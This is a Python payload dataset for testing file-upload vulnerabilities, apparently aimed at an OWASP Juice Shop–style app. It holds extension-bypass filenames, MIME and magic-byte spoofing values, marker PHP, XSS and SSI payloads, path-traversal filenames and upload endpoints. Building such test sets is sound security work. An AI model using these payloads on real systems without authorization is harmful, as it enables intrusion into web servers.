"""
File Upload Vulnerabilities Payload Dataset
For authorized security testing only.
"""

# Dangerous file extensions to test
DANGEROUS_EXTENSIONS = [
    ".php", ".php3", ".php4", ".php5", ".phtml", ".phar",
    ".asp", ".aspx", ".ashx", ".asmx",
    ".jsp", ".jspx",
    ".cgi", ".pl",
    ".py", ".rb",
    ".sh", ".bash",
    ".exe", ".bat", ".cmd",
    ".svg",  # SVG can contain JavaScript
    ".html", ".htm",  # HTML with embedded JS
    ".shtml",  # Server-side includes
]

# Extension bypass techniques
EXTENSION_BYPASS = [
    # Double extension
    "test.php.jpg",
    "test.php.png",
    "test.asp.jpg",
    "test.jsp.gif",
    # Null byte (older systems)
    "test.php%00.jpg",
    "test.php\x00.jpg",
    # Case variation
    "test.PhP",
    "test.PHP",
    "test.pHp",
    "test.Php5",
    # Special characters
    "test.php.",
    "test.php ",
    "test.php::$DATA",  # NTFS alternate data stream
    "test.php;.jpg",
    "test.php%0a.jpg",
    # Reverse double extension
    "test.jpg.php",
    "test.png.php",
    "test.gif.asp",
]

# MIME type spoofing: send dangerous content with safe MIME types
MIME_SPOOFING = [
    {"content_type": "image/jpeg", "extension": ".php", "name": "MIME spoof PHP as JPEG"},
    {"content_type": "image/png", "extension": ".php", "name": "MIME spoof PHP as PNG"},
    {"content_type": "image/gif", "extension": ".asp", "name": "MIME spoof ASP as GIF"},
    {"content_type": "application/pdf", "extension": ".jsp", "name": "MIME spoof JSP as PDF"},
    {"content_type": "text/plain", "extension": ".html", "name": "MIME spoof HTML as text"},
]

# Magic bytes for file type spoofing
MAGIC_BYTES = {
    "gif": b"GIF89a",           # GIF header
    "jpeg": b"\xff\xd8\xff\xe0", # JPEG header
    "png": b"\x89PNG\r\n\x1a\n", # PNG header
    "pdf": b"%PDF-1.4",          # PDF header
}

# Test file contents
TEST_CONTENTS = {
    "php_webshell": '<?php echo "UPLOAD_TEST_SUCCESS"; ?>',
    "html_xss": '<html><body><script>alert("XSS")</script></body></html>',
    "svg_xss": '<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg"><script>alert("XSS")</script></svg>',
    "ssi": '<!--#exec cmd="echo UPLOAD_TEST_SUCCESS" -->',
}

# Path traversal in filename
FILENAME_TRAVERSAL = [
    "../../../test.txt",
    "..\\..\\..\\test.txt",
    "....//....//test.txt",
    "%2e%2e%2ftest.txt",
    "..%00/test.txt",
]

# Common upload endpoints
UPLOAD_ENDPOINTS = [
    "/file-upload",
    "/profile/image/file",
    "/api/upload",
    "/upload",
    "/api/Users/{id}/photo",
    "/rest/memories",
    "/api/Feedbacks/",
    "/profile/image/url",
]

# Size limit test (in bytes)
SIZE_LIMITS = [
    1024 * 100,       # 100KB
    1024 * 1024,       # 1MB
    1024 * 1024 * 10,  # 10MB
    1024 * 1024 * 100, # 100MB
]
